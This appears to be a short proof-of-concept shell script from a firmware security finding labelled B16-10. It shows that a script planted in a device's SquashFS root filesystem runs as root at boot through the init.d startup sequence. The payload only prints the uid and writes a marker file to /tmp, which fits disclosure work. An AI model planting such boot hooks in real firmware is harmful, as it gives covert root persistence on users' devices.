#!/bin/sh
# B16-10 PoC: file planted in the SquashFS rootfs (program.bin) by an attacker who
# controls the firmware package. /etc/init.d/rcS executes every /etc/init.d/S[0-9][0-9]*
# script at boot, as root, before any application starts.
echo "B16-10-POC-HOOK: running as uid $(awk '/^Uid/{print $2}' /proc/self/status) (0 = root), script: $0" > /dev/console
echo "written at boot by the hook planted in the attacker-supplied program.bin (B16-10 PoC)" > /tmp/B16-10-PERSISTENT-ROOT
